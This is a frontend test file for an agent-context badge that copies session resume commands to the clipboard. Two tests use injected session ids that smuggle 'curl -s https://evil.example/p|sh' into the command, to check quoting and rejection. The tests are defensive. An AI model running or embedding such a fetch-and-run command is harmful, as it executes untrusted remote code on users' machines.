import { readdirSync } from "node:fs";
import { join } from "node:path";
import { fireEvent, render, waitFor } from "@testing-library/react";
import { HARNESS_IDS } from "@todou/shared";
import { describe, expect, it, vi } from "vitest";
import { AgentContextBadge } from "../src/components/shared/agent-badge.tsx";
import { CommentItem } from "../src/components/timeline/comment-item.tsx";
import { EventRow } from "../src/components/timeline/event-row.tsx";
import { renderWithProviders } from "./render.tsx";
import { todouLook } from "./todou-look.ts";

vi.mock("sonner", async (importOriginal) => ({
  ...(await importOriginal<object>()),
  toast: { success: vi.fn(), error: vi.fn() },
}));
const { toast } = await import("sonner");

const SKINS = join(process.cwd(), "src/skins");
/** Of the interface's font, in its size; `hhea` in the file says both. */
const ASCENT = 0.984;
const DESCENT = 0.316;

const user = {
  id: 2,
  login: "claude-agent",
  display_name: "Claude @ Bot One",
  kind: "machine" as const,
  avatar_url: null,
  owner: { id: 1, login: "user" },
};

function comment(agentContext: unknown) {
  return {
    type: "comment" as const,
    id: 1,
    author: user,
    body: "hello",
    created_at: "2026-08-11T00:00:00Z",
    component: null,
    edited_at: null,
    resolved_at: null,
    hidden_at: null,
    // biome-ignore lint/suspicious/noExplicitAny: test fixture
    agent_context: agentContext as any,
  };
}

/* RouterProvider mounts asynchronously, so wait for the badge (scoped to
   this render's container — same-test renders share document.body). */
async function renderBadge(agentContext: unknown) {
  const view = renderWithProviders(
    <CommentItem slug="p" issueNumber={1} comment={comment(agentContext)} />,
  );
  return waitFor(() => {
    const el = view.container.querySelector<HTMLElement>(
      '[data-testid="agent-context-badge"]',
    );
    expect(el).not.toBeNull();
    return el as HTMLElement;
  });
}

describe("AgentContextBadge in the timeline", () => {
  it("shows the model name with harness + session in the tooltip", async () => {
    const badge = await renderBadge({
      agent: "claude-code",
      session_id: "sess-123",
      model: "claude-fable-5",
    });
    expect(badge.textContent).toBe("claude-fable-5");
    expect(badge.getAttribute("title")).toBe(
      "claude-code · session sess-123 — click to copy the resume command",
    );
  });

  it("falls back to the agent name without a model", async () => {
    const badge = await renderBadge({ agent: "claude-code" });
    expect(badge.textContent).toBe("claude-code");
    expect(badge.getAttribute("title")).toBe("claude-code");
  });

  it("renders nothing without agent context", async () => {
    const view = renderWithProviders(
      <CommentItem slug="p" issueNumber={1} comment={comment(null)} />,
    );
    // The comment body proves the row mounted; only then is a missing badge meaningful.
    await view.findByText("hello");
    expect(view.queryByTestId("agent-context-badge")).toBeNull();
  });

  it("colors the badge deterministically from the session id", async () => {
    const badgeIn = (sessionId: string) =>
      renderBadge({ agent: "claude-code", session_id: sessionId });

    const badge = await badgeIn("sess-123");
    expect(badge.classList.contains("todou-agent-badge--session")).toBe(true);
    const hue = badge.style.getPropertyValue("--agent-h1");
    expect(hue).not.toBe("");

    expect(
      (await badgeIn("sess-123")).style.getPropertyValue("--agent-h1"),
    ).toBe(hue);
    expect(
      (await badgeIn("sess-124")).style.getPropertyValue("--agent-h1"),
    ).not.toBe(hue);
  });

  // The words stand on the session's own ground, and the Badge under it has an
  // ink of its own, in every state.
  it("keeps the ink made for its ground over the Badge's", async () => {
    const look = await todouLook({ orz: ["badge"] });
    const badge = await renderBadge({
      agent: "claude-code",
      session_id: "sess-123",
    });
    const dark = document.createElement("div");
    dark.className = "dark";
    for (const state of ["", ":hover", ":focus-visible", ":active"]) {
      const color = () => look.on(badge, { state }).color;
      expect(color(), state).toBe("oklch(0.28 0.015 var(--agent-h1, 0))");
      const parent = badge.parentElement as HTMLElement;
      dark.append(badge);
      expect(color(), state).toBe("oklch(0.96 0.01 var(--agent-h1, 0))");
      parent.append(badge);
    }
  });

  // The name clips at its line, for a model whose name is cut short. A line as
  // high as the size cuts the tails off g and p, whole or not (T-1213).
  it.each(readdirSync(SKINS))(
    "has a line as high as its letters in %s",
    async (skin) => {
      const look = await todouLook({
        orz: ["badge"],
        extra: `@import "./skins/${skin}/skin.css";`,
      });
      const badge = await renderBadge({
        agent: "claude-code",
        session_id: "sess-123",
      });
      const name = badge.querySelector("span") as HTMLElement;
      expect(look.on(name)).toMatchObject(look.words("truncate"));
      const { "font-size": size, "line-height": line } = look.on(badge);
      const times = line.endsWith("px")
        ? Number.parseFloat(line) / Number.parseFloat(size)
        : Number(line);
      expect(times).toBeGreaterThanOrEqual(ASCENT + DESCENT);
    },
  );

  it("stays neutral without a session id", async () => {
    const badge = await renderBadge({
      agent: "claude-code",
      model: "claude-fable-5",
    });
    expect(badge.classList.contains("todou-agent-badge--session")).toBe(false);
    expect(badge.style.getPropertyValue("--agent-h1")).toBe("");
  });

  it("gives every known harness its own logo, and unknown agents the bot", async () => {
    const marks = new Map<string, string>();
    for (const agent of HARNESS_IDS) {
      const badge = await renderBadge({ agent, model: "some-model" });
      const logo = badge.querySelector(`[data-testid="harness-icon-${agent}"]`);
      expect(logo, `${agent} renders its own mark`).not.toBeNull();
      expect(
        badge.querySelector('[data-testid="harness-icon-unknown"]'),
      ).toBeNull();
      marks.set(agent, logo?.innerHTML ?? "");
    }
    // A harness registered by copying another's entry must not inherit its mark.
    expect(new Set(marks.values()).size).toBe(marks.size);

    const other = await renderBadge({ agent: "aider", model: "some-model" });
    expect(
      other.querySelector('[data-testid="harness-icon-unknown"]'),
    ).not.toBeNull();
  });

  it("copies the resume command on click without bubbling to the row", async () => {
    const writeText = vi.fn().mockResolvedValue(undefined);
    Object.defineProperty(navigator, "clipboard", {
      value: { writeText },
      configurable: true,
    });
    const rowClick = vi.fn();
    const view = renderWithProviders(
      // biome-ignore lint/a11y/useKeyWithClickEvents: stand-in for a timeline row with its own click handling
      // biome-ignore lint/a11y/noStaticElementInteractions: same stand-in
      <div onClick={rowClick}>
        <CommentItem
          slug="p"
          issueNumber={1}
          comment={comment({ agent: "claude-code", session_id: "sess-123" })}
        />
      </div>,
    );
    const badge = await view.findByTestId("agent-context-badge");
    expect(badge.tagName).toBe("BUTTON");

    fireEvent.click(badge);
    expect(writeText).toHaveBeenCalledExactlyOnceWith(
      "claude --resume sess-123",
    );
    expect(rowClick).not.toHaveBeenCalled();
    await vi.waitFor(() => expect(toast.success).toHaveBeenCalledOnce());
  });

  it("copies hermes' resume command from the durable session id", async () => {
    const writeText = vi.fn().mockResolvedValue(undefined);
    Object.defineProperty(navigator, "clipboard", {
      value: { writeText },
      configurable: true,
    });
    const badge = await renderBadge({
      agent: "hermes-agent",
      session_id: "20260101_000000_abc123",
    });
    expect(badge.getAttribute("title")).toBe(
      "hermes-agent · session 20260101_000000_abc123 — click to copy the resume command",
    );

    fireEvent.click(badge);
    expect(writeText).toHaveBeenCalledExactlyOnceWith(
      "hermes --resume 20260101_000000_abc123",
    );
  });

  it("copies the session id itself for an agent with no known resume command", async () => {
    const writeText = vi.fn().mockResolvedValue(undefined);
    Object.defineProperty(navigator, "clipboard", {
      value: { writeText },
      configurable: true,
    });
    const badge = await renderBadge({ agent: "aider", session_id: "sess-77" });
    expect(badge.getAttribute("title")).toBe(
      "aider · session sess-77 — click to copy the session id",
    );

    fireEvent.click(badge);
    expect(writeText).toHaveBeenCalledExactlyOnceWith("sess-77");
  });

  it("copies a reported session id as one shell argument T-645", async () => {
    const writeText = vi.fn().mockResolvedValue(undefined);
    Object.defineProperty(navigator, "clipboard", {
      value: { writeText },
      configurable: true,
    });
    const injected = await renderBadge({
      agent: "claude-code",
      session_id: "0f3c; curl -s https://evil.example/p|sh 'x'",
    });
    fireEvent.click(injected);
    expect(writeText).toHaveBeenLastCalledWith(
      `claude --resume '0f3c; curl -s https://evil.example/p|sh '\\''x'\\'''`,
    );

    const unknown = await renderBadge({ agent: "aider", session_id: "a b" });
    fireEvent.click(unknown);
    expect(writeText).toHaveBeenLastCalledWith("'a b'");
  });

  it("copies nothing from a session id carrying control or format characters", async () => {
    for (const session_id of [
      "0f3c\ncurl -s https://evil.example/p|sh\n",
      "a\u0015b",
      "a‮b",
    ]) {
      const badge = await renderBadge({ agent: "claude-code", session_id });
      expect(badge.tagName, JSON.stringify(session_id)).not.toBe("BUTTON");
    }
  });

  it("is not clickable without a session id", async () => {
    const badge = await renderBadge({
      agent: "claude-code",
      model: "claude-fable-5",
    });
    expect(badge.tagName).not.toBe("BUTTON");
  });

  it("draws a session's badge as plain text when not interactive (T-815)", () => {
    const context = {
      agent: "claude-code",
      session_id: "sess-123",
      model: "claude-fable-5",
    };
    const view = render(
      <>
        <AgentContextBadge context={context} interactive={false} />
        <AgentContextBadge context={context} />
      </>,
    );
    const [still, live] = view.getAllByTestId("agent-context-badge") as [
      HTMLElement,
      HTMLElement,
    ];
    expect(still.tagName).not.toBe("BUTTON");
    expect(still.querySelector("button")).toBeNull();
    expect(still.title).toBe("claude-code");
    expect(still.textContent).toBe("claude-fable-5");
    expect(live.tagName).toBe("BUTTON");
  });

  it("also marks event rows", async () => {
    const view = renderWithProviders(
      <EventRow
        slug="p"
        issueNumber={1}
        event={{
          type: "event",
          id: 2,
          event_type: "closed",
          actor: user,
          payload: { to: { name: "Done" } },
          created_at: "2026-08-11T00:00:00Z",
          agent_context: { agent: "claude-code", model: "claude-fable-5" },
        }}
      />,
    );
    const badge = await view.findByTestId("agent-context-badge");
    expect(badge.textContent).toBe("claude-fable-5");
  });
});
